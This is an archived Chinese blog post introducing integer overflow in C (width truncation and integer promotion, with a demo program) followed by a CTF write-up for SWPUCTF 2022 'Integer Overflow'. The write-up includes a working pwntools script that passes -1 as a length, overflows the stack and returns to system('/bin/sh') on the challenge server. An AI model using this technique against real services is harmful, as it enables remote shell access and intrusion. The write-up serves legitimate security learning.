---
title: PWN入门-整数溢出
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2024/03/10/PWN%E5%85%A5%E9%97%A8-%E6%95%B4%E6%95%B0%E6%BA%A2%E5%87%BA
published_at: '2024-03-10'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- PWN
summary: PWN入门-整数溢出基础知识宽度溢出&整形提升12345678910111213141516171819#include <cstdio>void main(void){ int l=0xabcddcba; short s=l;
  char c=l; //宽度溢出 printf("l=0x%x(%d bits)\n",l
license: 版权归原作者所有
content_hash: sha256:948b18b6bea5a96041f0502557e19397825bb160cd3e5ed0656096a95c8ffb55
---

> **原文标题**：PWN入门-整数溢出
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2024/03/10/PWN%E5%85%A5%E9%97%A8-%E6%95%B4%E6%95%B0%E6%BA%A2%E5%87%BA>
> **发布日期**：2024-03-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 基础知识

### 宽度溢出&整形提升

```c
#include <cstdio>
void main(void){
    int l=0xabcddcba;
    short s=l;
    char c=l;
    //宽度溢出
    printf("l=0x%x(%d bits)\n",l,sizeof(l)*8);
    printf("s=0x%x(%d bits)\n",s,sizeof(s)*8);
    printf("c=0x%x(%d bits)\n",c,sizeof(c)*8);
    //整形提升
    printf("s+c=0x%x(%d bits)\n",s+c,sizeof(s+c)*8);
    return 0;
};
/*
    l=0xabcddcba(32 bits)
    s=0xffffdcba(16 bits)
    c=0xffffffba(8 bits)
    s+c=0xffffdc74(32 bits)
*/
```

## 做题

### [SWPUCTF 2022 新生赛]Integer Overflow

看到整数溢出点为`size_t`类型，该类型在x86架构下相当于`unsigned int`，在x64下相当于`unsigned long long int`。输入“-1”，即`nbytes[0]`为0xFFFFFFFF，相当于符号位为1，当然不大于10。

这里看到PLT表段命名为“.plt.sec”，即CET-IBT机制开启，缓解COP/JOP攻击。`endbr32`汇编指令为了保证是从正确的位置跳转到正确的位置，但这里没有发挥作用。

看到函数`pwn_me`中，`system`没法用，但看他调用方法为push传参。正常情况下，push参数后`call _system`需要`push eip`，所以在system地址和shellcode之间随便搞一个数覆盖。

```python
from pwn import *
context(log_level='debug',os='linux',arch='i386')
p=remote("node5.anna.nssctf.cn",28564)
elf=ELF("./attachment")
p.recvuntil("Tell me your choice:")
p.sendline(b'1')
p.recvuntil("First input the length of your name:")
p.sendline(b'-1')
p.recvuntil("\x1B[36m What's u name?\n\x1B[0m")
stack_overflow=cyclic(0x20+4)
system_addr=p32(elf.sym["system"])
rip_padding=p32(0)
str_bin_sh_addr=p32(next(elf.search(b'/bin/sh\x00')))
payload1=flat([stack_overflow,system_addr,rip_padding,str_bin_sh_addr])
p.sendline(payload1)
p.interactive()
```
